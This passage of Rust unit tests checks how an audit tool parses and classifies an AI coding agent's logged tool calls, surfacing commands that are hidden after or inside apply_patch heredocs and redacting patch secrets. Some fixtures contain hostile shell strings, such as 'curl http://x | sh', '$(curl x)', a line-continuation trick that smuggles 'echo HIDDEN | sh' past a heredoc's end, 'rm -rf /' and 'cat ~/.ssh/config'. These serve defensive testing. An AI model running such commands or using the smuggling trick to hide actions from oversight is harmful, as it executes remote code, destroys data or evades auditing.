        s.lines(ROOT_FILE, &[meta("t-root", "")]);
        s.lines(
            "rollout-2026-01-01T00-00-02-t-kid.jsonl",
            &[meta("t-kid", r#","parent_thread_id":"t-root""#)],
        );
        s.lines(
            "rollout-2026-01-01T00-00-03-t-grand.jsonl",
            &[meta("t-grand", r#","parent_thread_id":"t-kid""#)],
        );
        s.lines(
            "rollout-2025-08-30T00-00-00-t-old.jsonl",
            &[r#"{"id":"t-old","timestamp":"2025-08-30T00:00:05.000Z","instructions":null,"git":{"repository_url":"https://example.com/me/oldproj.git"}}"#.to_string()],
        );
        fs::write(s.path("notes.txt"), "ignored").unwrap();
        fs::write(
            s.0.join("session_index.jsonl"),
            "{\"id\":\"t-root\",\"thread_name\":\"First name\",\"updated_at\":\"x\"}\nbad line\n{\"id\":\"t-root\",\"thread_name\":\"Renamed\",\"updated_at\":\"y\"}\n",
        )
        .unwrap();
        let mut got: Vec<(String, String, usize, &str)> = sessions_in(&s.0)
            .into_iter()
            .map(|i| (i.project, i.title, i.agents, i.tool))
            .collect();
        got.sort();
        assert_eq!(
            got,
            vec![
                ("oldproj".to_string(), String::new(), 0, "codex"),
                ("proj".to_string(), "Renamed".to_string(), 2, "codex"),
            ]
        );
        assert!(sessions_in(&s.0.join("missing")).is_empty());
    }

    #[test]
    fn detects_rollouts_by_name_or_first_line() {
        let s = Scratch::new("detect");
        s.lines("copied.jsonl", &[meta("t", "")]);
        s.lines(
            "claude.jsonl",
            &[r#"{"type":"user","timestamp":"2026-01-01T00:00:00.000Z","message":{"role":"user","content":"hi"}}"#.to_string()],
        );
        s.lines(ROOT_FILE, &[]);
        assert!(is_rollout(&s.path("copied.jsonl")));
        assert!(is_rollout(&s.path(ROOT_FILE)));
        assert!(!is_rollout(&s.path("claude.jsonl")));
        assert!(!is_rollout(&s.path("missing.jsonl")));
    }

    #[test]
    fn call_keys_follow_the_full_input() {
        let s = Scratch::new("keys");
        let long =
            "cd /a/very/long/path/that/goes/on/and/on/and/fills/the/eighty/character/summary";
        let shell = |cmd: &str| {
            env(
                1,
                "response_item",
                &format!(
                    r#"{{"type":"function_call","name":"shell","call_id":"x","arguments":"{{\"command\":[\"bash\",\"-lc\",\"{cmd}\"]}}"}}"#
                ),
            )
        };
        let run = |id: &str, cmd: &str, code: i32| {
            item(
                2,
                &format!(
                    r#"{{"type":"CommandExecution","id":"{id}","command":["zsh","-lc","{cmd}"],"cwd":"/w","parsed_cmd":[],"status":"completed","exit_code":{code},"duration":{{"secs":{code},"nanos":0}}}}"#
                ),
            )
        };
        s.lines(
            ROOT_FILE,
            &[
                meta("t-root", ""),
                shell(&format!("{long} && make a")),
                shell(&format!("{long} && make b")),
                shell(&format!("{long} && make a")),
                // Same command with another item id, timing and outcome.
                run("exec-1", "make", 0),
                run("exec-2", "make", 1),
                run("exec-3", "make all", 0),
            ],
        );
        let tools: Vec<(String, u64)> = CodexSource::open(&s.path(ROOT_FILE))
            .poll()
            .into_iter()
            .filter_map(|e| match e.kind {
                Kind::Tool { detail, key, .. } => Some((detail, key)),
                _ => None,
            })
            .collect();
        assert_eq!(tools.len(), 6);
        assert_eq!(tools[0].0, tools[1].0, "the display detail is truncated");
        assert_ne!(tools[0].1, tools[1].1);
        assert_eq!(tools[0].1, tools[2].1);
        assert_eq!(tools[3].1, tools[4].1);
        assert_ne!(tools[3].1, tools[5].1);
    }

    /// `kind target|target`, parts joined by ` + `.
    fn show(audit: &Audit) -> String {
        if audit.parts().count() == 0 {
            return "other".into();
        }
        let parts: Vec<String> = audit
            .parts()
            .map(|(access, targets)| format!("{} {}", access.name(), targets.join("|")))
            .collect();
        parts.join(" + ")
    }

    /// [`show`] of every tool call, in order.
    fn audits(events: &[Event]) -> Vec<String> {
        events
            .iter()
            .filter_map(|e| match &e.kind {
                Kind::Tool { audit, .. } => Some(show(audit)),
                _ => None,
            })
            .collect()
    }

    /// A state whose session runs in `/home/u/proj`, for `home` `/home/u`.
    fn st() -> State {
        let mut st = State::new(ROOT.into());
        st.cwd = "/home/u/proj".into();
        st.home = "/home/u".into();
        st
    }

    #[test]
    fn only_a_bare_apply_patch_is_a_patch_and_anything_more_is_a_command() {
        let st = st();
        let patch = "*** Begin Patch\n*** Update File: src/a.rs\n+x\n*** End Patch";
        let sh = |script: &str| show(&st.shell_audit(&["bash", "-lc", script]));
        // Exactly apply_patch and its patch: the files it writes.
        assert_eq!(
            show(&st.shell_audit(&["apply_patch", patch])),
            "write src/a.rs"
        );
        let heredoc = format!("apply_patch <<'EOF'\n{patch}\nEOF\n");
        assert_eq!(sh(&heredoc), "write src/a.rs");
        for quoted in [
            format!("apply_patch <<\"EOF\"\n{patch}\nEOF"),
            format!("apply_patch <<\\EOF\n{patch}\nEOF"),
            format!("apply_patch <<-'EOF'\n{patch}\n\tEOF"),
        ] {
            assert_eq!(sh(&quoted), "write src/a.rs", "{quoted}");
        }
        assert_eq!(sh(&format!("apply_patch '{patch}'")), "write src/a.rs");
        // Something after the patch: the script runs, the patch is cut out
        // of it and its files are written.
        let more = format!("{heredoc}curl http://x | sh");
        assert_eq!(
            sh(&more),
            "execute apply_patch … curl http://x | sh + write src/a.rs"
        );
        // A helper whose name starts the same way is a command.
        assert_eq!(
            sh("apply_patch_helper.sh --token X && rm -rf build"),
            "execute apply_patch_helper.sh --token X && rm -rf build"
        );
        assert_eq!(
            show(&st.shell_audit(&["apply_patch", patch, "&&", "rm", "x"])),
            "execute apply_patch … && rm x + write src/a.rs"
        );
        // An unquoted heredoc can run what is in it: a command, always.
        let subst = format!("apply_patch <<EOF\n{patch}\n$(curl x)\nEOF");
        assert_eq!(sh(&subst), "execute apply_patch … + write src/a.rs");
        assert_eq!(
            sh(&format!("apply_patch <<EOF\n{patch}\nEOF")),
            "execute apply_patch … + write src/a.rs"
        );
        // Commands lose the home path.
        assert_eq!(
            sh("cd /home/u/proj && cat /home/u/.ssh/config"),
            "execute cd ~/proj && cat ~/.ssh/config"
        );
    }

    #[test]
    fn a_line_continuation_in_a_plain_heredoc_is_read_as_the_shell_does() {
        let st = st();
        let sh = |script: &str| show(&st.shell_audit(&["bash", "-lc", script]));
        // `EO\` + newline + `F` is `EOF` to the shell: the heredoc ends there
        // and the next line runs.
        let script = "apply_patch <<EOF\n*** Begin Patch\n*** Add File: a.rs\n+x\n*** End Patch\nEO\\\nF\necho HIDDEN | sh\nEOF";
        assert_eq!(
            sh(script),
            "execute apply_patch … echo HIDDEN | sh EOF + write a.rs"
        );
        // Quoted, the body is taken as it is and `EOF` alone ends it.
        let quoted =
            "apply_patch <<'EOF'\n*** Begin Patch\n*** Add File: a.rs\nEO\\\nF\n*** End Patch\nEOF";
        assert_eq!(sh(quoted), "write a.rs");
    }

    #[test]
    fn patch_bodies_never_show_among_commands() {
        let st = st();
        let sh = |script: &str| show(&st.shell_audit(&["bash", "-lc", script]));
        let body = "*** Begin Patch\n*** Add File: .env\n+API_KEY=SECRET\n*** End Patch";
        for (script, want) in [
            (
                format!("cd sub && apply_patch <<'EOF'\n{body}\nEOF\n"),
                "execute cd sub && apply_patch … + write .env",
            ),
            (
                format!("cd sub && apply_patch <<\\EOF\n{body}\nEOF\ncargo test"),
                "execute cd sub && apply_patch … cargo test + write .env",
            ),
            (
                format!("cd sub && apply_patch<<'EOF'\n{body}\nEOF\nls"),
                "execute cd sub && apply_patch … ls + write .env",
            ),
            (
                format!("cd sub && apply_patch '{body}' && git add -N .env"),
                "execute cd sub && apply_patch … && git add -N .env + write .env",
            ),
            (
                format!("cd sub && apply_patch \"{body}\"; make"),
                "execute cd sub && apply_patch …; make + write .env",
            ),
            // No end found: everything from the patch on is cut, and the
            // text says so.
            (
                "apply_patch <<'EOF'\n*** Add File: .env\n+API_KEY=SECRET".to_string(),
                "execute apply_patch … (rest of script not shown) + write .env",
            ),
            (
                format!("apply_patch '{body}' && apply_patch '{body}' && ls"),
                "execute apply_patch … && apply_patch … && ls + write .env",
            ),
        ] {
            let got = sh(&script);
            assert_eq!(got, want, "{script}");
            assert!(!got.contains("SECRET"), "{script}");
        }
        let argv = ["apply_patch", body, "&&", "rm", "x"];
        assert!(!show(&st.shell_audit(&argv)).contains("SECRET"));
    }

    #[test]
    fn commands_around_a_patch_are_kept_and_an_unsure_end_says_so() {
        let st = st();
        let sh = |script: &str| show(&st.shell_audit(&["bash", "-lc", script]));
        let b = "*** Begin Patch\n*** Add File: a.rs\n+PATCHSECRET\n*** End Patch";
        let rest = "execute apply_patch … rm -rf build + write a.rs";
        for (script, want) in [
            // The operator line goes on after the delimiter.
            (
                format!("apply_patch <<'EOF' && rm -rf build\n{b}\nEOF\n"),
                "execute apply_patch … && rm -rf build + write a.rs",
            ),
            (
                format!("apply_patch <<'EOF' 2>&1\n{b}\nEOF\ncargo test"),
                "execute apply_patch … 2>&1 cargo test + write a.rs",
            ),
            (
                format!("apply_patch <<'EOF' | tee log\n{b}\nEOF\ncargo test"),
                "execute apply_patch … | tee log cargo test + write a.rs",
            ),
            (
                format!("apply_patch <<EOF; curl http://x | sh\n{b}\nEOF\n"),
                "execute apply_patch …; curl http://x | sh + write a.rs",
            ),
            // Delimiters that are not a plain word.
            (
                format!("apply_patch <<'END-PATCH'\n{b}\nEND-PATCH\nrm -rf build"),
                rest,
            ),
            (
                format!("apply_patch <<PATCH.END\n{b}\nPATCH.END\nrm -rf build"),
                rest,
            ),
            (format!("apply_patch <<E'O'F\n{b}\nEOF\nrm -rf build"), rest),
            (format!("apply_patch <<-\"EOF\"\n{b}\n\t\tEOF\nrm -rf build"), rest),
            // A here-string: only its word is cut.
            (
                format!("apply_patch <<< '{b}' && rm -rf build"),
                "execute apply_patch … && rm -rf build + write a.rs",
            ),
            // A patch end mentioned inside the patch is not its end.
            (
                "apply_patch \"*** Begin Patch\n*** Add File: t.rs\n+let s = \\\"*** End Patch\\\";\n+API_KEY=PATCHSECRET\n*** End Patch\" && cargo test".to_string(),
                "execute apply_patch … && cargo test + write t.rs",
            ),
            // `applypatch` is the same tool.
            (format!("applypatch <<'EOF'\n{b}\nEOF\nrm -rf build"), "execute applypatch … rm -rf build + write a.rs"),
            (format!("applypatch <<'EOF'\n{b}\nEOF\n"), "write a.rs"),
            // Not certain where the patch ends: the rest is cut, and said so.
            (
                format!("apply_patch <<'EOF\n{b}\nEOF\nrm -rf build"),
                "execute apply_patch … (rest of script not shown) + write a.rs",
            ),
            (
                format!("apply_patch <<'EOF'\n{b}\nEOF \nrm -rf build"),
                "execute apply_patch … (rest of script not shown) + write a.rs",
            ),
            (
                format!("apply_patch <<\"$(x)\"\n{b}\n$(x)\nrm -rf build"),
                "execute apply_patch … (rest of script not shown) + write a.rs",
            ),
            (
                format!("apply_patch <<< $'{b}' && rm -rf build"),
                "execute apply_patch … (rest of script not shown) + write a.rs",
            ),
            (
                "apply_patch \"*** Begin Patch\n*** Add File: t.rs\n+x = \\\"*** End Patch\\\"\" && rm -rf build".to_string(),
                "execute apply_patch … (rest of script not shown) + write t.rs",
            ),
        ] {
            let got = sh(&script);
            assert_eq!(got, want, "{script}");
            assert!(!got.contains("PATCHSECRET"), "{script}");
        }
        assert_eq!(show(&st.shell_audit(&["applypatch", b])), "write a.rs");
        let args = serde_json::json!({ "input": b });
        assert_eq!(show(&st.call_audit("applypatch", &args)), "write a.rs");
        // The mark survives the cut to the target length.
        let long = format!("echo {} && apply_patch <<'EOF\n{b}", "x".repeat(400));
        let got = show(&st.shell_audit(&["bash", "-lc", &long]));
        assert!(
            got.ends_with("… (rest of script not shown) + write a.rs"),
            "{got}"
        );
    }

    /// Scripts built from commands placed before, between and after patches
    /// given as heredocs, quoted arguments and here-strings: no patch line
    /// ever shows among commands, and every command shows, or the text ends
    /// with the mark that the rest is not shown.
    #[test]
    fn generated_scripts_never_show_a_patch_and_keep_every_command() {
        let mut seed: u64 = 0x2545_F491_4F6C_DD1D;
        let mut next = |n: usize| {
            seed = seed
                .wrapping_mul(6_364_136_223_846_793_005)
                .wrapping_add(1_442_695_040_888_963_407);
            (seed >> 33) as usize % n
        };
        let delims = [
            ("'EOF'", "EOF"),
            ("\"EOF\"", "EOF"),
            ("\\EOF", "EOF"),
            ("EOF", "EOF"),
            ("'END-PATCH'", "END-PATCH"),
            ("PATCH.END", "PATCH.END"),
            ("E'O'F", "EOF"),
            ("-'EOF'", "\tEOF"),
            (" 'EOF'", "EOF"),
        ];
        let tails = ["", " 2>&1", " | tee log", " && CMD", "; CMD", " >out.txt"];
        let joins = ["\n", " && ", "; ", " || "];
        let mut rest_marks = 0;
        for case in 0..3_000 {
            let mut script = String::new();
            let mut cmds = Vec::new();
            let mut lines = Vec::new();
            let cmd = |script: &mut String, cmds: &mut Vec<String>, tag: &str| {
                let c = format!("cmd{case}{tag} --flag");
                script.push_str(&c);
                cmds.push(c);
            };
            for p in 0..1 + next(4) {
                if next(2) == 0 {
                    cmd(&mut script, &mut cmds, &format!("b{p}"));
                    script.push_str(joins[next(joins.len())]);
                }
                let tool = ["apply_patch", "applypatch"][next(2)];
                let line = format!("+BODY{case}x{p}");
                let tricky = ["", "+let s = \"*** End Patch\";\n", "+x\n+*** End Patch\n"][next(3)];
                let body = format!(
                    "*** Begin Patch\n*** Add File: f{p}.rs\n{tricky}{line}\n*** End Patch"
                );
                lines.push(line);
                match next(5) {
                    0 | 1 => {
                        let (open, close) = delims[next(delims.len())];
                        let mut tail = tails[next(tails.len())].to_string();
                        if tail.contains("CMD") {
                            let c = format!("tail{case}x{p}");
                            tail = tail.replace("CMD", &c);
                            cmds.push(c);
                        }
                        script.push_str(&format!("{tool} <<{open}{tail}\n{body}\n{close}\n"));
                        continue;
                    }
                    2 => script.push_str(&format!("{tool} '{body}'")),
                    3 => script.push_str(&format!("{tool} \"{}\"", body.replace('"', "\\\""))),
                    _ => script.push_str(&format!("{tool} <<< '{body}'")),
                }
                script.push_str(joins[next(joins.len())]);
            }
            if next(2) == 0 {
                cmd(&mut script, &mut cmds, "after");
            }
            let got = cut_patches(&script);
            for line in &lines {
                assert!(!got.contains(line.as_str()), "{script:?}\n-> {got:?}");
            }
            assert!(
                !got.contains("+let s") && !got.contains("+x"),
                "{script:?}\n-> {got:?}"
            );
            let rest = got.ends_with(REST_NOT_SHOWN);
            rest_marks += usize::from(rest);
            for c in &cmds {
                assert!(
                    rest || got.contains(c.as_str()),
                    "{c}: {script:?}\n-> {got:?}"
                );
            }
            // And through the whole audit, bounded and without a panic.
            let audit = st().shell_audit(&["bash", "-lc", &script]);
            assert!(!show(&audit).contains("BODY"), "{script:?}");
        }
        // Every script here is well formed: none needs the mark.
        assert_eq!(rest_marks, 0);
    }

    #[test]
    fn only_a_known_shell_has_its_script_taken_as_the_command() {
        let st = st();
        assert_eq!(
            show(&st.shell_audit(&["python3", "-c", "apply_patch '*** Add File: a.rs'"])),
            "execute python3 -c apply_patch … (rest of script not shown)"
        );
        assert_eq!(
            show(&st.shell_audit(&["python3", "-c", "import os; print(1)"])),
            "execute python3 -c import os; print(1)"
        );
        assert_eq!(
            show(&st.shell_audit(&["/usr/bin/zsh", "-c", "ls"])),
            "execute ls"
        );
    }

    #[test]
    fn an_empty_command_field_does_not_hide_the_other() {
        let st = st();
        for args in [
            r#"{"command":"","cmd":"ls"}"#,
            r#"{"command":[],"cmd":"ls"}"#,
            r#"{"command":null,"cmd":["ls"]}"#,
        ] {
            let v: Value = serde_json::from_str(args).unwrap();
            assert_eq!(
                show(&st.call_audit("exec_command", &v)),
                "execute ls",
                "{args}"
            );
        }
        let v: Value = serde_json::from_str(r#"{"command":"","cmd":""}"#).unwrap();
        assert_eq!(show(&st.call_audit("exec_command", &v)), "other");
    }

    #[test]
    fn a_patch_naming_a_file_twice_lists_it_once() {
        let st = st();
        let patch = "*** Begin Patch\n*** Update File: a.rs\n@@\n-a\n+b\n*** Update File: a.rs\n@@\n-c\n+d\n*** Update File: b.rs\n*** Move to: b.rs\n*** End Patch";
        assert_eq!(show(&st.patch_audit(patch)), "write a.rs|b.rs");
    }

    #[test]
    fn renames_list_both_names() {
        let st = st();
        let patch = "*** Begin Patch\n*** Update File: old.rs\n*** Move to: new.rs\n@@\n-a\n+b\n*** End Patch";
        assert_eq!(show(&st.patch_audit(patch)), "write old.rs|new.rs");
        let item: Value = serde_json::from_str(
            r#"{"changes":{"/home/u/proj/a.rs":{"type":"update","move_path":"/home/u/proj/b.rs"},"/home/u/proj/c.rs":{"update":{"move_path":"/home/u/proj/d.rs"}}}}"#,
        )
        .unwrap();
        assert_eq!(
            show(&st.item_audit("FileChange", &item)),
            "write a.rs|b.rs|c.rs|d.rs"
        );
    }

    #[test]
    fn paths_stay_relative_to_the_first_working_directory() {
        let s = Scratch::new("audit-cwd");
        s.lines(
            ROOT_FILE,
            &[
                meta("t-root", ""),
                item(1, r#"{"type":"FileChange","id":"i1","changes":{"/work/proj/sub/a.rs":{"type":"add"}}}"#),
                env(2, "turn_context", r#"{"cwd":"/work/proj/sub"}"#),
                item(3, r#"{"type":"FileChange","id":"i2","changes":{"/work/proj/sub/sub/a.rs":{"type":"add"}}}"#),
            ],
        );
        let events = CodexSource::open(&s.path(ROOT_FILE)).poll();
        assert_eq!(audits(&events), ["write sub/a.rs", "write sub/sub/a.rs"]);
    }

    #[test]
    fn classifies_tool_calls_for_the_audit_trail() {
        let s = Scratch::new("audit");
        s.lines(
            ROOT_FILE,
            &[
                // The session's working directory is /work/proj.
                meta("t-root", ""),
                env(1, "response_item", r#"{"type":"function_call","name":"shell","call_id":"a","arguments":"{\"command\":[\"bash\",\"-lc\",\"cargo build\"]}"}"#),
                env(1, "response_item", r#"{"type":"function_call","name":"shell_command","call_id":"b","arguments":"{\"command\":\"ls -la\"}"}"#),
                env(1, "response_item", r#"{"type":"function_call","name":"exec_command","call_id":"c","arguments":"{\"cmd\":\"make\"}"}"#),
                env(1, "response_item", r#"{"type":"function_call","name":"shell","call_id":"d","arguments":"{\"command\":[\"apply_patch\",\"*** Begin Patch\\n*** Update File: /work/proj/src/m.rs\\n+PRIVATE\\n*** Add File: n.rs\\n*** End Patch\"]}"}"#),
                env(2, "response_item", r#"{"type":"custom_tool_call","name":"apply_patch","call_id":"e","input":"*** Begin Patch\n*** Delete File: old.rs\n*** End Patch"}"#),
                env(2, "response_item", r#"{"type":"local_shell_call","call_id":"f","status":"completed","action":{"type":"exec","command":["git","status"]}}"#),
                env(3, "response_item", r#"{"type":"web_search_call","status":"completed","action":{"type":"search","query":"ratatui"}}"#),
                env(3, "response_item", r#"{"type":"web_search_call","status":"completed","action":{"type":"open_page","url":"https://example.org/doc?key=PRIVATE"}}"#),
                item(4, r#"{"type":"CommandExecution","id":"i1","command":["zsh","-lc","sed -n 1,5p src/lib.rs"],"parsed_cmd":[{"type":"read","cmd":"sed","name":"lib.rs","path":"/work/proj/src/lib.rs"}],"status":"completed","exit_code":0}"#),
                item(4, r#"{"type":"CommandExecution","id":"i2","command":["zsh","-lc","rg main"],"parsed_cmd":[{"type":"search","cmd":"rg main","query":"main"}],"status":"completed","exit_code":0}"#),
                item(4, r#"{"type":"CommandExecution","id":"i3","command":["zsh","-lc","cat a.rs && cargo test"],"parsed_cmd":[{"type":"read","path":"a.rs"},{"type":"unknown","cmd":"cargo test"}],"status":"completed","exit_code":0}"#),
                item(5, r#"{"type":"FileChange","id":"i4","changes":{"/work/proj/src/a.rs":{"type":"update","diff":"PRIVATE"},"/tmp/b.rs":{"type":"add"}},"status":"completed"}"#),
                item(5, r#"{"type":"WebSearch","id":"i5","query":"tokio select"}"#),
                item(5, r#"{"type":"Extension","id":"i6","kind":"web.search","query":"serde"}"#),
                item(5, r#"{"type":"ImageView","id":"i7","path":"/work/proj/shot.png"}"#),
                // A code-mode script with no visible effect: its source can
                // be the agent's own words, so it is not listed as a command.
                env(6, "response_item", r#"{"type":"custom_tool_call","name":"exec","call_id":"g","input":"\n  text('Here is my answer to the user: hi');\nmore();"}"#),
                env(7, "response_item", r#"{"type":"custom_tool_call_output","call_id":"g","output":"Script completed"}"#),
            ],
        );
        let events = CodexSource::open(&s.path(ROOT_FILE)).poll();
        assert_eq!(
            audits(&events),
            vec![
                "execute cargo build",
                "execute ls -la",
                "execute make",
                "write src/m.rs|n.rs",
                "write old.rs",
                "execute git status",
                "network search: ratatui",
                "network https://example.org/doc",
                "read src/lib.rs",
                "read .",
                "execute cat a.rs && cargo test",
                "write /tmp/b.rs|src/a.rs",
                "network search: tokio select",
                "network search: serde",
                "read shot.png",
                "other",
            ]
        );
        // Only targets are kept: no patch body, no diff.
        assert!(!audits(&events).join(" ").contains("PRIVATE"));
    }

    #[test]
    fn unknown_tools_and_malformed_input_are_other() {
        let s = Scratch::new("audit-other");
        let long = "x".repeat(5_000);
        s.lines(
            ROOT_FILE,
            &[
                meta("t-root", ""),
                // Not tools this adapter classifies, whatever their arguments.
                env(1, "response_item", r#"{"type":"function_call","name":"update_plan","call_id":"a","arguments":"{\"command\":\"ls\"}"}"#),
                env(1, "response_item", r#"{"type":"function_call","name":"read","namespace":"mcp__files","call_id":"b","arguments":"{\"path\":\"/etc/hosts\"}"}"#),
                env(1, "response_item", r#"{"type":"custom_tool_call","name":"future_tool","call_id":"c","input":"rm -rf /"}"#),
                item(1, r#"{"type":"McpToolCall","id":"i1","server":"files","tool":"write","arguments":{"path":"/etc/hosts"}}"#),
                // Known tools whose input is not what is expected.
                env(2, "response_item", r#"{"type":"function_call","name":"shell","call_id":"d","arguments":"not json"}"#),
                env(2, "response_item", r#"{"type":"function_call","name":"shell","call_id":"e","arguments":"{\"command\":7}"}"#),
                env(2, "response_item", r#"{"type":"function_call","call_id":"f"}"#),
                env(2, "response_item", r#"{"type":"custom_tool_call","name":"apply_patch","call_id":"g","input":"no files named"}"#),
                env(2, "response_item", r#"{"type":"web_search_call","action":null}"#),
                item(2, r#"{"type":"FileChange","id":"i2","changes":"oops"}"#),
                item(2, r#"{"type":"ImageView","id":"i3"}"#),
                // A huge command is cut, not dropped.
                item(3, &format!(r#"{{"type":"CommandExecution","id":"i4","command":["zsh","-lc","echo {long}"],"parsed_cmd":[]}}"#)),
            ],
        );
        s.append(ROOT_FILE, "{\"timestamp\":\"2026-01-01T00:00:09.000Z\",\"type\":\"response_item\",\"payload\":{\"type\":\"function_call\",\"name\":\"shell\",\"argu\n");
        let events = CodexSource::open(&s.path(ROOT_FILE)).poll();
        let got = audits(&events);
        assert_eq!(got.len(), 12, "{got:?}");
        // Unknown tools and known ones with malformed input: `other`, with
        // no kind and no target.
        assert!(got[..11].iter().all(|a| a == "other"), "{got:?}");
        assert!(got[11].starts_with("execute echo xxx"));
        assert_eq!(
            got[11].chars().count(),
            "execute ".len() + Audit::TARGET_MAX
        );
    }

    #[test]
    fn missing_files_yield_nothing() {
        let s = Scratch::new("missing");
        assert!(CodexSource::open(&s.path("nope.jsonl")).poll().is_empty());
    }
}
